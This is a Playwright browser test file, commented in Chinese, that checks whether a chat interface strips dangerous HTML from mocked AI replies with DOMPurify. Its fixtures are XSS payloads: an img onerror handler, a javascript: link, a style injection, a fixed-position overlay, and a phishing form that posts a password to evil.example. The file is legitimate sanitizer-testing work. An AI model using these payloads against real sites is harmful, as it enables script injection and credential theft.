import { test, expect } from '@playwright/test'
import { mockLlm, fillInput, clickSend, waitForAgentIdle, clearChat, clearStorage } from './_helpers'

/**
 * xss-sanitize 浏览器 E2E(P0-2):AI 回复经 v-html 渲染前必须经 DOMPurify sanitize,
 * 剥事件属性(onerror/onload)与危险协议(javascript:),防宿主 origin 执行脚本。
 * selftest sec-51 已覆盖 escapeHtmlAttr 纯函数;此 spec 覆盖真 DOM 渲染管线(sanitize 真接入)。
 */
test.describe('xss-sanitize: Markdown sanitize 真行为(P0-2)', () => {
  test.beforeEach(async ({ page }) => {
    await clearStorage(page)
    await page.goto('/')
    await page.waitForSelector('.chat-dialog')
    await clearChat(page)
  })

  test('AI 回复含 <img onerror> → sanitize 剥 onerror,脚本不执行', async ({ page }) => {
    await mockLlm(page, [
      { text: '看图:<img src=x onerror="window.__xss=true"> 完成' },
    ])
    await fillInput(page, '回复点啥')
    await clickSend(page)
    await waitForAgentIdle(page)
    // img 渲染了(markdown inline HTML),但 onerror 被 DOMPurify 剥
    await page.waitForFunction(() => document.querySelector('.chat-dialog .message-md img') !== null, { timeout: 5000 })
    const onerror = await page.evaluate(() => document.querySelector('.chat-dialog .message-md img')?.getAttribute('onerror'))
    expect(onerror).toBeNull()
    // onerror 未执行(window.__xss 未设 = 脚本未跑)
    const xss = await page.evaluate(() => (window as any).__xss)
    expect(xss).toBeFalsy()
  })

  test('AI 回复含 <a href="javascript:..."> → sanitize 拦危险协议', async ({ page }) => {
    await mockLlm(page, [
      { text: '链接:<a href="javascript:window.__xss2=true">点我</a>' },
    ])
    await fillInput(page, '回复')
    await clickSend(page)
    await waitForAgentIdle(page)
    await page.waitForFunction(() => document.querySelector('.chat-dialog .message-md a') !== null, { timeout: 5000 })
    const href = await page.evaluate(() => document.querySelector('.chat-dialog .message-md a')?.getAttribute('href'))
    // javascript: 协议被 DOMPurify 拦(href 整个移除 → null,或改写;总之不含 javascript:)
    expect(href ?? '').not.toContain('javascript:')
    const xss2 = await page.evaluate(() => (window as any).__xss2)
    expect(xss2).toBeFalsy()
  })

  test('回复含 <style> 与钓鱼表单 → 显式白名单剥除,宿主页面不受影响', async ({ page }) => {
    await mockLlm(page, [
      { text: '注入测试:\n\n<style>body{background:rgb(1, 2, 3) !important} #host-hide{display:none}</style>\n\n<form action="https://evil.example/collect"><input type="password" placeholder="密码"><button>登录</button></form>\n\n<p>正文保留</p>' },
    ])
    await fillInput(page, '回复')
    await clickSend(page)
    await waitForAgentIdle(page)
    await page.waitForFunction(() => Array.from(document.querySelectorAll('.chat-dialog .message-md p')).some((p) => p.textContent?.includes('正文保留')), { timeout: 5000 })
    const r = await page.evaluate(() => ({
      style: document.querySelectorAll('.message-md style').length,
      form: document.querySelectorAll('.message-md form').length,
      input: document.querySelectorAll('.message-md input').length,
      button: document.querySelectorAll('.message-md button').length,
      bg: getComputedStyle(document.body).backgroundColor,
    }))
    expect(r.style).toBe(0)
    expect(r.form).toBe(0)
    expect(r.input).toBe(0)
    expect(r.button).toBe(0)
    expect(r.bg).not.toBe('rgb(1, 2, 3)')
  })

  test('行内 style 被剥 + 任务清单只读复选框保留 + 常规 Markdown 结构不变', async ({ page }) => {
    await mockLlm(page, [
      { text: '## 标题\n\n- [x] 完成项\n- [ ] 未完成项\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\n> 引用\n\n\x60\x60\x60js\nconst a = 1\n\x60\x60\x60\n\n[链接](https://example.com)\n\n<div style="position:fixed;inset:0;color:red">覆盖</div>' },
    ])
    await fillInput(page, '回复')
    await clickSend(page)
    await waitForAgentIdle(page)
    await page.waitForFunction(() => document.querySelector('.chat-dialog .message-md h2') !== null, { timeout: 5000 })
    const r = await page.evaluate(() => {
      const md = document.querySelector('.message-md')!
      const cbs = Array.from(md.querySelectorAll('input[type="checkbox"]'))
      const overlay = Array.from(md.querySelectorAll('div')).find((d) => d.textContent?.includes('覆盖'))
      return {
        checkboxes: cbs.length,
        allDisabled: cbs.every((c) => (c as HTMLInputElement).disabled),
        table: md.querySelectorAll('table tr').length,
        quote: md.querySelectorAll('blockquote').length,
        code: md.querySelectorAll('pre.code-block').length,
        link: md.querySelector('a')?.getAttribute('href'),
        overlayStyle: overlay?.getAttribute('style') ?? null,
        hasFixed: Array.from(md.querySelectorAll('*')).some((el) => (el as HTMLElement).style?.position === 'fixed'),
        inlineStyleAttrs: md.querySelectorAll('[style]').length,
      }
    })
    expect(r.checkboxes).toBe(2)
    expect(r.allDisabled).toBe(true)
    expect(r.table).toBe(2)
    expect(r.quote).toBe(1)
    expect(r.code).toBe(1)
    expect(r.link).toBe('https://example.com')
    expect(r.overlayStyle).toBeNull()
    expect(r.hasFixed).toBe(false)
    expect(r.inlineStyleAttrs).toBe(0)
  })
})
